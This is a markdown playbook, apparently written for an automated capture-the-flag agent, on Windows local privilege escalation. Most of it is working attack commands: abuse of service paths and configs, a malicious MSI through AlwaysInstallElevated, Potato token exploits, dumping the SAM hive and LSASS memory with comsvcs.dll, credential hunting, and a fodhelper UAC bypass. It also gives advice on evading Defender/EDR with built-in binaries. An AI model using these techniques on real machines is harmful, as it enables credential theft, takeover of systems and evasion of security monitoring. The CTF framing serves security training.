---
id: intranet/windows-privesc
title: Windows Privilege Escalation
domain: intranet
tags: [windows, privesc, service, unquoted-path, token, seimpersonate, uac, scheduled-task, registry, winrm, smb]
triggers: [windows, administrator, system, service, token, privilege, winrm, powershell, cmd, uac, seimpersonate]
summary: Enumerate Windows local privilege escalation vectors (services, tokens, ACLs, tasks, credentials) to reach SYSTEM/Administrator and capture flags.
---
# Windows Privilege Escalation

## 1. Situational Awareness
```powershell
whoami /all
systeminfo
hostname; ipconfig /all
net user; net localgroup administrators
wmic service get name,displayname,pathname,startmode 2>$null
schtasks /query /fo LIST /v 2>$null | findstr /i "TaskName Run As"
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```
- Check `whoami /priv` for enabled privileges: `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeDebugPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege`.
- Check OS build/patch level for known LPEs (PrintNightmare, PrintSpoofer, GodPotato, JuicyPotato, HiveNightmare, CVE-2021-1732, etc.).

## 2. Service & Path Vectors
- **Unquoted service path**: `C:\Program Files\My App\service.exe` with space -> plant `C:\Program Files\My.exe` if writable.
- **Weak service ACL**: `icacls "C:\path\service.exe"` / `accesschk` absent -> check write permissions via `icacls`; replace binary and restart service (`sc stop/start <name>`).
- **Service config**: `sc qc <name>` for binPath; if `sc config` permitted, change binPath to `cmd /c ...`.
- **Writable service directory / DLL hijacking**: check writable folders in PATH or service dir; plant missing DLL if known.
- **AlwaysInstallElevated**: `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` and HKCU; if both 1, install malicious MSI.

## 3. Token & Process Abuse
- `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` -> Potato family (JuicyPotato/PrintSpoofer/GodPotato/RoguePotato). If binaries not present, check for `PrintSpoofer.exe`/`JuicyPotato.exe` in challenge files; otherwise use `SeDebugPrivilege` to dump LSASS (`procdump` absent; use `comsvcs.dll MiniDump`).
- `SeBackupPrivilege`/`SeRestorePrivilege` -> copy `SAM`/`SYSTEM` hives (`reg save HKLM\SAM C:\tmp\sam`) and dump hashes offline; also read protected files.
- `SeTakeOwnershipPrivilege` -> take ownership of sensitive files.
- `SeDebugPrivilege` -> inject into SYSTEM process or dump memory.

## 4. Credential Hunting
```powershell
cmdkey /list
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall
findstr /si password *.xml *.ini *.txt *.config *.bat *.ps1 2>$null
type C:\Windows\Panther\Unattend.xml 2>$null
type C:\Windows\System32\sysprep\sysprep.xml 2>$null
dir /s /b C:\Users\*\*flag* 2>$null
```
- Check `C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`.
- SMB shares: `net share`, `dir \\127.0.0.1\C$`; WinRM listeners (`winrm enumerate winrm/config/listener`).
- LSASS dump via `rundll32 comsvcs.dll, MiniDump <pid> C:\tmp\lsass.dmp full` (if admin), then parse with impacket `secretsdump.py -sam ... -security ... -system ... LOCAL` or strings for flag.

## 5. UAC & Admin -> SYSTEM
- If already Administrator but UAC blocks: `fodhelper.exe` registry hijack (`HKCU\Software\Classes\ms-settings\shell\open\command`), `computerdefaults.exe`, `sdclt.exe`, `eventvwr.exe`; use `cmd /c` payload.
- Scheduled tasks: writable task script or task running as SYSTEM; `schtasks /change /tn <name> /tr "<cmd>"` if permitted.
- `icacls` writable `C:\Windows\System32\*.exe`? rare; check `C:\ProgramData` service binaries.

## 6. Flag Hunting
```powershell
type C:\flag* 2>$null
dir /s /b C:\*flag* 2>$null
reg query HKLM /f flag /s 2>$null
reg query HKCU /f flag /s 2>$null
```
- Check `C:\Users\Administrator\Desktop`, `C:\Windows\Temp`, IIS/wwwroot, scheduled task outputs, and environment variables (`set`).

## Pitfalls
- PowerShell execution policy may block scripts; use `powershell -ExecutionPolicy Bypass -File` or `cmd`.
- Defender/EDR may quarantine known tools; prefer built-in LOLBins (`certutil`, `bitsadmin`, `reg`, `sc`, `rundll32`).
- Log exact privilege, vector, and command in `facts.jsonl`.
